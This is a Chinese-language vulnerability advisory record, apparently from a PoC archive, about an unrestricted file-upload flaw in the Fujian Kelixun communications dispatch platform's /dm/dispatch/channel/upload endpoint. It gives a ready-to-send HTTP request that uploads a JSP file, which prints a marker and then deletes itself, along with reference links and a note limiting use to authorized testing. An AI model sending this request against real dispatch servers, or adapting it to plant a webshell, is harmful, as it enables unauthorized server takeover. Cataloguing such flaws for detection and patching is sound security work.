---
title: 福建科立讯通信指挥调度平台 /dm/dispatch/channel/upload 文件上传漏洞
cve: ''
severity: 严重
type: 文件上传
vendor: ''
product: 福建科立讯通信指挥调度平台
published: '2026-03-13'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/MEBX4lweBWsajag87CNJcbzfqSwZZ94o4TuaN9AJYsj1mte9OyCRsdQTyVSyC6T-4_rbfNDBBoNK3wPrp00vKjd3ufgsW593sacWMkghSpBiomra4BzvRPrklyC76TtZmAnD0dMkSbO9fofE6qQ6dC8
references:
- https://stemcellsclinical.com/vulnerability?page=4
- https://mrxn.net/jswz/custom-zx-upload-rce.html
- https://cloud.tencent.com/developer/article/2440967
- https://github.com/adysec/POC/blob/main/wpoc/%E7%A6%8F%E5%BB%BA%E7%A7%91%E7%AB%8B%E8%AE%AF%E9%80%9A%E4%BF%A1/%E7%A6%8F%E5%BB%BA%E7%A7%91%E7%AB%8B%E8%AE%AF%E9%80%9A%E4%BF%A1%E6%9C%89%E9%99%90%E5%85%AC%E5%8F%B8%E6%8C%87%E6%8C%A5%E8%B0%83%E5%BA%A6%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0uploadgps.php%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.cnvd.org.cn/flaw/show/CNVD-2024-23806
---

# 福建科立讯通信指挥调度平台 /dm/dispatch/channel/upload 文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/MEBX4lweBWsajag87CNJcbzfqSwZZ94o4TuaN9AJYsj1mte9OyCRsdQTyVSyC6T-4_rbfNDBBoNK3wPrp00vKjd3ufgsW593sacWMkghSpBiomra4BzvRPrklyC76TtZmAnD0dMkSbO9fofE6qQ6dC8) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：文件上传
- **影响产品**：福建科立讯通信指挥调度平台
- **收录日期**：2026-03-13
- **PoC 状态**：Public

## 描述

福建科立讯通信指挥调度平台是一款用于应急通信和指挥调度的专业软件系统。其 /dm/dispatch/channel/upload 接口在文件上传过程中，未对上传文件的类型、扩展名及内容进行充分的安全校验与过滤，导致攻击者可以上传包含恶意代码的JSP等WebShell文件。该漏洞可导致攻击者完全控制服务器，窃取敏感数据或作为进一步内网渗透的跳板，利用门槛低且危害极大，建议相关单位立即排查并修复此高危漏洞。

## PoC

```http
POST /dm/dispatch/channel/upload HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_14_3) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/12.0.3 Safari/605.1.15
Content-Length: 268
Content-Type: multipart/form-data; boundary=----WebKitFormBoundarymktQ1NxGS3TKIY1T
Accept-Encoding: gzip
Connection: close

------WebKitFormBoundarymktQ1NxGS3TKIY1T
Content-Disposition: form-data; name="file"; filename="a2CACC82.jsp"

<% out.println("60BAEa0a"); new java.io.File(application.getRealPath(request.getServletPath())).delete(); %>
------WebKitFormBoundarymktQ1NxGS3TKIY1T--
```

独立文件：[`pocs/2026/2026_福建科立讯通信指挥调度平台-dm-dispatch-channel-upload-文件上传漏洞.http`](../../pocs/2026/2026_福建科立讯通信指挥调度平台-dm-dispatch-channel-upload-文件上传漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://stemcellsclinical.com/vulnerability?page=4
- https://mrxn.net/jswz/custom-zx-upload-rce.html
- https://cloud.tencent.com/developer/article/2440967
- https://github.com/adysec/POC/blob/main/wpoc/%E7%A6%8F%E5%BB%BA%E7%A7%91%E7%AB%8B%E8%AE%AF%E9%80%9A%E4%BF%A1/%E7%A6%8F%E5%BB%BA%E7%A7%91%E7%AB%8B%E8%AE%AF%E9%80%9A%E4%BF%A1%E6%9C%89%E9%99%90%E5%85%AC%E5%8F%B8%E6%8C%87%E6%8C%A5%E8%B0%83%E5%BA%A6%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0uploadgps.php%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.cnvd.org.cn/flaw/show/CNVD-2024-23806
